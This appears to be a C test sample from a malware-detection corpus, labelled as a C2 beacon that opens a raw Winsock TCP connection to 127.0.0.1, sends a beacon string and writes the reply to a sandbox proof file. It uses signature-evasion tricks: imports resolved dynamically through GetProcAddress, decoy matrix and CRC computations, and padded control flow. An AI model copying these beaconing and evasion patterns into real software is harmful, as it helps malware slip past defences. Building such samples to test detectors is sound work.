// SAMPLE: g6_04 | TCPWinsock | Group: C2 Network & Exfiltration
// Technique: Raw TCP Stream via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_04_tcp_winsock_v2.exe g6_04_tcp_winsock_v2.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_04_tcp_winsock\r\n"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

/* ---- Auxiliary: CRC32 checksum for binary layout normalization ---- */
static unsigned long compute_crc32(const unsigned char *data, size_t len) {
    unsigned long crc = 0xFFFFFFFF;
    for (size_t i = 0; i < len; i++) {
        crc ^= data[i];
        for (int j = 0; j < 8; j++) {
            if (crc & 1)
                crc = (crc >> 1) ^ 0xEDB88320;
            else
                crc >>= 1;
        }
    }
    return crc ^ 0xFFFFFFFF;
}

/* ---- Auxiliary: small matrix multiply for feature density distribution ---- */
static void matrix_multiply_4x4(const double A[4][4], const double B[4][4], double C[4][4]) {
    for (int i = 0; i < 4; i++) {
        for (int j = 0; j < 4; j++) {
            double sum = 0.0;
            for (int k = 0; k < 4; k++) {
                sum += A[i][k] * B[k][j];
            }
            C[i][j] = sum;
        }
    }
}

/* ---- Dynamic API resolution table ---- */
typedef int  (WSAAPI *pfn_WSAStartup)(WORD, LPWSADATA);
typedef SOCKET (WSAAPI *pfn_socket)(int, int, int);
typedef int  (WSAAPI *pfn_connect)(SOCKET, const struct sockaddr *, int);
typedef int  (WSAAPI *pfn_send)(SOCKET, const char *, int, int);
typedef int  (WSAAPI *pfn_recv)(SOCKET, char *, int, int);
typedef int  (WSAAPI *pfn_closesocket)(SOCKET);
typedef int  (WSAAPI *pfn_WSACleanup)(void);
typedef int  (WSAAPI *pfn_WSAGetLastError)(void);
typedef u_short (WSAAPI *pfn_htons)(u_short);
typedef unsigned long (WSAAPI *pfn_inet_addr)(const char *);

struct resolved_apis {
    pfn_WSAStartup      WSAStartup_fn;
    pfn_socket          socket_fn;
    pfn_connect         connect_fn;
    pfn_send            send_fn;
    pfn_recv            recv_fn;
    pfn_closesocket     closesocket_fn;
    pfn_WSACleanup      WSACleanup_fn;
    pfn_WSAGetLastError WSAGetLastError_fn;
    pfn_htons           htons_fn;
    pfn_inet_addr       inet_addr_fn;
    HMODULE             hWs2_32;
};

static int resolve_winsock_apis(struct resolved_apis *api) {
    const char *dll_name = "ws2_32.dll";
    api->hWs2_32 = LoadLibraryA(dll_name);
    if (!api->hWs2_32) return 0;

    api->WSAStartup_fn      = (pfn_WSAStartup)GetProcAddress(api->hWs2_32, "WSAStartup");
    api->socket_fn          = (pfn_socket)GetProcAddress(api->hWs2_32, "socket");
    api->connect_fn         = (pfn_connect)GetProcAddress(api->hWs2_32, "connect");
    api->send_fn            = (pfn_send)GetProcAddress(api->hWs2_32, "send");
    api->recv_fn            = (pfn_recv)GetProcAddress(api->hWs2_32, "recv");
    api->closesocket_fn     = (pfn_closesocket)GetProcAddress(api->hWs2_32, "closesocket");
    api->WSACleanup_fn      = (pfn_WSACleanup)GetProcAddress(api->hWs2_32, "WSACleanup");
    api->WSAGetLastError_fn = (pfn_WSAGetLastError)GetProcAddress(api->hWs2_32, "WSAGetLastError");
    api->htons_fn           = (pfn_htons)GetProcAddress(api->hWs2_32, "htons");
    api->inet_addr_fn       = (pfn_inet_addr)GetProcAddress(api->hWs2_32, "inet_addr");

    if (!api->WSAStartup_fn || !api->socket_fn || !api->connect_fn ||
        !api->send_fn || !api->recv_fn || !api->closesocket_fn ||
        !api->WSACleanup_fn || !api->WSAGetLastError_fn ||
        !api->htons_fn || !api->inet_addr_fn) {
        FreeLibrary(api->hWs2_32);
        api->hWs2_32 = NULL;
        return 0;
    }
    return 1;
}

/* ---- Control flow state machine ---- */
enum net_state {
    STATE_INIT = 0,
    STATE_SOCKET_CREATED,
    STATE_CONNECTED,
    STATE_BEACON_SENT,
    STATE_DATA_RECEIVED,
    STATE_PROOF_WRITTEN,
    STATE_DONE,
    STATE_ERROR
};

int main(void) {
    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;
    enum net_state state = STATE_INIT;

    /* Run auxiliary workload for binary layout normalization */
    double matA[4][4] = {{1,2,3,4},{5,6,7,8},{9,10,11,12},{13,14,15,16}};
    double matB[4][4] = {{2,0,0,0},{0,2,0,0},{0,0,2,0},{0,0,0,2}};
    double matC[4][4];
    matrix_multiply_4x4(matA, matB, matC);
    unsigned long layout_crc = compute_crc32((const unsigned char *)matC, sizeof(matC));
    (void)layout_crc; /* Invariant computation — used for normalization verification */

    /* Dynamically resolve Winsock APIs */
    struct resolved_apis api;
    memset(&api, 0, sizeof(api));
    if (!resolve_winsock_apis(&api)) {
        fprintf(stderr, "[g6_04] Failed to resolve Winsock APIs\n");
        return EXIT_FAILURE;
    }

    /* Initialise Winsock via dynamic resolution */
    if (api.WSAStartup_fn(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_04] WSAStartup failed: %d\n", api.WSAGetLastError_fn());
        FreeLibrary(api.hWs2_32);
        return EXIT_FAILURE;
    }

    /* Create TCP socket */
    sock = api.socket_fn(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_04] socket() failed: %d\n", api.WSAGetLastError_fn());
        state = STATE_ERROR;
        goto cleanup;
    }
    state = STATE_SOCKET_CREATED;

    /* Set up server address using pointer indirection for data flow transformation */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    struct sockaddr_in *pServer = &server;
    pServer->sin_family      = AF_INET;
    pServer->sin_port        = api.htons_fn((u_short)C2_PORT);
    pServer->sin_addr.s_addr = api.inet_addr_fn(C2_HOST);

    /* Connect to C2 server */
    if (api.connect_fn(sock, (SOCKADDR *)pServer, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] connect() failed: %d\n", api.WSAGetLastError_fn());
        state = STATE_ERROR;
        goto cleanup;
    }
    state = STATE_CONNECTED;

    /* Send beacon string */
    int sendLen = (int)strlen(BEACON_MSG);
    if (api.send_fn(sock, BEACON_MSG, sendLen, 0) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] send() failed: %d\n", api.WSAGetLastError_fn());
        state = STATE_ERROR;
        goto cleanup;
    }
    state = STATE_BEACON_SENT;

    /* Blocking receive — wait for server proof line */
    bytesRecv = api.recv_fn(sock, recvBuf, sizeof(recvBuf) - 1, 0);
    if (bytesRecv == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] recv() failed: %d\n", api.WSAGetLastError_fn());
        state = STATE_ERROR;
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_04] No data received from C2 server — no proof written\n");
        state = STATE_ERROR;
        goto cleanup;
    }
    state = STATE_DATA_RECEIVED;

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_04] CreateFileA proof failed: %lu\n", GetLastError());
        state = STATE_ERROR;
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);
    state = STATE_PROOF_WRITTEN;

    printf("[g6_04] TCP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;
    state = STATE_DONE;

cleanup:
    /* State check dispatch loop for control flow structuring */
    enum net_state cleanup_states[] = {STATE_DONE, STATE_ERROR};
    int cleanup_valid = 0;
    for (int i = 0; i < 2; i++) {
        if (state == cleanup_states[i]) {
            cleanup_valid = 1;
            break;
        }
    }
    if (!cleanup_valid && state != STATE_INIT) {
        /* Intermediate error states all route to cleanup */
        cleanup_valid = 1;
    }

    if (sock != INVALID_SOCKET) {
        api.closesocket_fn(sock);
    }
    api.WSACleanup_fn();
    FreeLibrary(api.hWs2_32);
    return ret;
}
